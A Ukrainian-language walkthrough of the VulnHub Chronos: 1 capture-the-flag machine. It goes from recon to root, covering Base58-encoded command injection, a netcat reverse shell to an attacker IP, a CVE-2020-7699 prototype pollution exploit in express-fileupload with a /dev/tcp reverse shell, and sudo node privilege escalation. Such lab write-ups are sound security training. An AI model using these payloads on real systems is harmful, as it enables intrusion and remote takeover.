# Chronos: 1 — CTF Walkthrough

> **Платформа:** VulnHub  
> **Ціль:** Chronos: 1  
> **Рівень складності:** Середній (Medium)  
> **Основні напрямки:** Web Enumeration, Command Injection, Prototype Pollution, Privilege Escalation  
> **Мета:** Отримати root-доступ до цільової машини та прочитати фінальний флаг.

---

## 1. Розвідка (Reconnaissance)

### 1.1 Виявлення цільової машини

На першому етапі було проведено пошук активних пристроїв у локальній віртуальній мережі.

```bash
sudo netdiscover -r 192.168.56.0/24
```

*Примітка: IP-адреси атакуючої та цільової машин можуть відрізнятися залежно від конфігурації мережі.*

**Результат:** Цільову машину було виявлено за IP-адресою `192.168.56.110`.

### 1.2 Сканування портів та визначення сервісів

Наступним кроком було сканування портів з визначенням версій запущених сервісів.

```bash
sudo nmap -sV 192.168.56.110
```

**Результати сканування:**

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3
80/tcp   open  http    Apache httpd 2.4.29 ((Ubuntu))
8000/tcp open  http    Node.js Express framework
```

У результаті сканування було виявлено три відкриті порти:

- **22/tcp** — SSH (OpenSSH 7.6p1)
- **80/tcp** — HTTP (Apache 2.4.29)
- **8000/tcp** — HTTP (Node.js Express)

---

## 2. Дослідження веб-додатку (Web Enumeration)

### 2.1 Аналіз веб-додатку на порту 80

У браузері відкриваємо:

```text
http://192.168.56.110/
```

На сторінці відображається веб-додаток із назвою **Chronos**.

Налаштовуємо Burp Suite як проксі браузера та перехоплюємо HTTP-запит.

Під час аналізу запиту виявляємо значення заголовка `Host`:

```text
chronos.local
```

Додаємо відповідний запис до `/etc/hosts`:

```bash
192.168.56.110 chronos.local
```

Веб-додаток відображає поточну дату та час.

![Web page on port 80](/AC-Chronos/src/80.png)

### 2.2 Аналіз вихідного коду сторінки

Під час перегляду вихідного коду сторінки (View Page Source) виявляємо JavaScript-код, який формує запит до серверного компонента.

![Source JavaScript](/AC-Chronos/src/useragent.png)

Запит містить такі параметри:

```text
http://chronos.local:8000/date?format=4ugYDuAkScCG5gMcZjEN3mALyG1dD5ZYsiCfWvQ2w9anYGyL

User-Agent: Chronos
```

**Основні спостереження:**

- Запит надсилається на порт `8000`, де працює сервіс Node.js.
- Параметр `format` містить закодований рядок.
- Заголовок `User-Agent` має значення `Chronos`.

Це може свідчити про наявність серверної логіки, яка обробляє дані, передані користувачем.

---

## 3. Аналіз HTTP-запиту

Запит було передано до Burp Suite Repeater, де HTTP-метод змінено з `OPTIONS` на `GET`.

У відповідь сервер повернув:

```text
Permission Denied
```

![Permission denied](/AC-Chronos/src/permdeniedburp.png)

Це вказує на те, що сервер перевіряє заголовок `User-Agent`.

Модифікуємо запит, встановивши відповідне значення заголовка:

```http
User-Agent: Chronos
```

Після відправлення модифікованого запиту сервер повертає поточну дату та час.

![Date and time response](/AC-Chronos/src/datetime.png)

Таким чином, підтверджено, що сервер приймає запити з очікуваним значенням `User-Agent`.

---

## 4. Виявлення Command Injection

### 4.1 Декодування параметра `format`

Параметр `format` містить незрозумілий закодований рядок.

За допомогою [CyberChef](https://gchq.github.io/CyberChef/) визначаємо, що використовується кодування **Base58**.

Результат декодування:

```text
'+Today is %A, %B %d, %Y %H:%M:%S.'
```

Цей рядок відповідає формату виводу команди `date` у Linux.

### 4.2 Перевірка на Command Injection

Перевіряємо можливість виконання сторонніх команд шляхом додавання команди `id` до початкового рядка.

Тестовий payload:

```bash
'+Today is %A, %B %d, %Y %H:%M:%S.';id
```

Після кодування payload у Base58 отримуємо:

```text
6o4pVfNt5u68hvKNrAyNuyr7at25Ddm18CEZm8JmX2GYysMajg6f
```

Надсилаємо запит за допомогою `curl`:

```bash
curl -s "http://192.168.56.110:8000/date?format=6o4pVfNt5u68hvKNrAyNuyr7at25Ddm18CEZm8JmX2GYysMajg6f" -H "User-Agent: Chronos"
```

У відповідь отримуємо:

```text
Something went wrong
```

Аналогічні результати отримуємо під час тестування альтернативних роздільників команд та форматів payload:

```text
'+Today is %A, %B %d, %Y %H:%M:%S.';id
'+Today is %A, %B %d, %Y %H:%M:%S.'|id
'+Today is %A, %B %d, %Y %H:%M:%S.'`id`
'+Today is %A, %B %d, %Y %H:%M:%S.' && id
```

### 4.3 Аналіз поведінки серверної частини

Судячи з поведінки додатку, серверна частина очікує отримати результат у певному форматі, характерному для команди `date`.

Виконання інших команд, наприклад `id` або `whoami`, може призводити до помилки в логіці обробки результату.

Сервер повертає загальне повідомлення про помилку, яке потенційно приховує успішне виконання команди.

На основі отриманих результатів сформовано гіпотезу, що виконання команд можливе, однак їхній вивід некоректно обробляється або не повертається через HTTP-відповідь.

Для перевірки цієї гіпотези було вирішено спробувати встановити reverse shell, який забезпечує окремий канал зв'язку між цільовою та атакуючою машинами.

---

## 5. Отримання Reverse Shell

### 5.1 Запуск listener

На атакуючій машині запускаємо Netcat listener:

```bash
sudo nc -lvnp 4444
```

### 5.2 Підготовка payload

Для пошуку відповідного payload використовуємо матеріали [Swissky's InternalAllTheThings](https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/#netcat-openbsd).

Payload, використаний у лабораторії:

```bash
+;rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 192.168.56.108 4444 >/tmp/f
```

Після кодування payload у Base58 отримуємо:

```text
EcB9cZgbzTtgaQW76vMz2e7qSJQB79hjmYdH6T59wWFymhzEUT9YN34QczSsQrzatGs96pHBtbEciHop7shzJTJGmgXGLPmf8opNHNNEceKZtymRxshw
```

### 5.3 Надсилання запиту

Надсилаємо запит із закодованим payload:

```bash
curl -s "http://192.168.56.110:8000/date?format=EcB9cZgbzTtgaQW76vMz2e7qSJQB79hjmYdH6T59wWFymhzEUT9YN34QczSsQrzatGs96pHBtbEciHop7shzJTJGmgXGLPmf8opNHNNEceKZtymRxshw" -H "User-Agent: Chronos"
```

**Результат:** У терміналі Netcat успішно отримуємо reverse shell.

![www-data access](/AC-Chronos/src/www-data.png)

Оболонка працює з привілеями користувача `www-data`.

Перевіряємо поточну робочу директорію:

```bash
pwd
```

```text
/opt/chronos
```

---

## 6. Ідентифікація вразливості

### 6.1 Дослідження файлової системи

Після отримання первинного доступу проводимо дослідження файлової системи.

```bash
ls -la /opt/
```

Виявляємо такі директорії:

```text
chronos
chronos-v2
```

Знаходимо директорію серверної частини:

```text
/opt/chronos-v2/backend/
```

Переглядаємо файл `package.json`:

```bash
cat /opt/chronos-v2/backend/package.json
```

![package.json](/AC-Chronos/src/packagejson.png)

### 6.2 Виявлення вразливої залежності

Початковий пошук за допомогою `searchsploit express-fileupload` не дав релевантних результатів, тому продовжуємо дослідження залежності в інтернеті.

Виявлено, що додаток використовує:

```text
express-fileupload version 1.1.7-alpha.3
```

Під час дослідження було виявлено критичну вразливість:

- **CVE-2020-7699** — Remote Code Execution (RCE), пов'язана з Prototype Pollution у `express-fileupload`.

![CVE](/AC-Chronos/src/cve.png)

Подальше дослідження дозволило знайти публічно доступний exploit.

![Exploit source](/AC-Chronos/src/revshellsource.png)

---

## 7. Ескалація привілеїв через CVE-2020-7699

### 7.1 Запуск другого listener

На атакуючій машині запускаємо новий Netcat listener:

```bash
sudo ncat -lvnp 4443
```

### 7.2 Експлуатація Prototype Pollution

З наявної reverse shell виконуємо exploit, спрямований на вразливий локальний Node.js backend, який працює на порту `8080`.

```bash
python3 -c "import requests; cmd='bash -c \"bash -i >& /dev/tcp/192.168.56.108/4443 0>&1\"'; requests.post('http://127.0.0.1:8080', files={'__proto__.outputFunctionName': (None, f\"x;process.mainModule.require('child_process').exec('{cmd}');x\")}); requests.get('http://127.0.0.1:8080')"
```

**Результат:** Отримуємо нову оболонку з підвищеними привілеями.

![imera](/AC-Chronos/src/imera.png)

### 7.3 Отримання User Flag

Знаходимо файл `user.txt` у директорії `/home/imera`.

```bash
cd /home/imera
cat user.txt
```

Вміст файлу містить Base64-кодований рядок:

```bash
echo 'byBjaHJvbm9zIHBlcm5hZWkgZmlsZSBtb3UK' | base64 -d
```

![User flag decoded](/AC-Chronos/src/usertxtdecode.png)

Результат декодування:

```text
o chronos pernaei file mou
```

---

## 8. Ескалація привілеїв до Root

Перевіряємо дозволи sudo для поточного користувача за допомогою `sudo -l`.

![sudo -l](/AC-Chronos/src/sudoL.png)

Виявлено, що користувач може виконувати такі бінарні файли від імені будь-якого користувача, включно з root, без введення пароля:

- `/usr/local/bin/npm`
- `/usr/local/bin/node`

Аргументи для виконання цих бінарних файлів не обмежені.

### 8.1 Експлуатація sudo-конфігурації

Використовуємо [GTFOBins](https://gtfobins.org/gtfobins/node/#reverse-shell) для пошуку способу ескалації привілеїв за допомогою Node.js.

![GTFOBins](/AC-Chronos/src/gtfobins.png)

Виконуємо команду для створення оболонки:

```bash
sudo node -e 'require("child_process").spawn("/bin/sh", {stdio: [0, 1, 2]})'
```

**Результат:** Успішно отримуємо root-привілеї.

![Privilege escalation](/AC-Chronos/src/node.png)

Перевіряємо поточного користувача:

```bash
whoami
```

```text
root
```

---

## 9. Отримання Root Flag

Переходимо до директорії `/root/` та отримуємо фінальний флаг.

![Root flag](/AC-Chronos/src/root.png)

```bash
cat /root/root.txt
```

Вміст файлу:

```text
YXBvcHNlIHNpb3BpIG1hemV1b3VtZSBvbmVpcmEK
```

Декодуємо флаг за допомогою Base64:

```bash
echo "YXBvcHNlIHNpb3BpIG1hemV1b3VtZSBvbmVpcmEK" | base64 -d
```

![Root flag decoded](/AC-Chronos/src/rootdecode.png)

Результат декодування:

```text
apopse siopi mazeuoume oneira
```

**Фінальний флаг успішно отримано. CTF завершено.**

---

## 10. Висновок (Conclusion)

### Підсумок Attack Path

| Етап | Результат |
|---|---|
| Reconnaissance | Виявлено IP-адресу цільової машини та проведено сканування портів |
| Enumeration | Виявлено HTTP-сервіси на портах 80 та 8000 |
| Web Analysis | Досліджено веб-додаток Chronos та його JavaScript-запити |
| Validation Bypass | Модифіковано заголовок User-Agent для обходу перевірки |
| Initial Exploitation | Виявлено Command Injection у механізмі обробки параметра date |
| Initial Access | Отримано reverse shell із правами `www-data` |
| Vulnerability Discovery | Виявлено вразливу залежність `express-fileupload` |
| Exploitation | Використано CVE-2020-7699 (Prototype Pollution) |
| Privilege Escalation | Виявлено некоректно налаштовані sudo-права для Node.js |
| Root Access | Отримано root-привілеї через Node.js |
| Post-Exploitation | Отримано та декодовано фінальний флаг |

### Продемонстровані навички (Key Skills)

- Network Reconnaissance та сканування портів за допомогою Nmap.
- Web Application Enumeration.
- Аналіз HTTP-запитів та заголовків.
- Burp Suite Proxy та Repeater.
- Маніпуляція HTTP-заголовками.
- Base58 encoding та decoding.
- Аналіз та експлуатація Command Injection.
- Отримання Reverse Shell.
- Linux Filesystem Enumeration.
- Аналіз вразливостей Node.js залежностей.
- CVE Research та Exploit Analysis.
- Prototype Pollution Exploitation.
- Linux Privilege Escalation через некоректну конфігурацію sudo.
- GTFOBins-based privilege escalation.
- Base64 decoding та отримання CTF-флагів.

---

**Статус CTF: Completed — Root Access Obtained.**
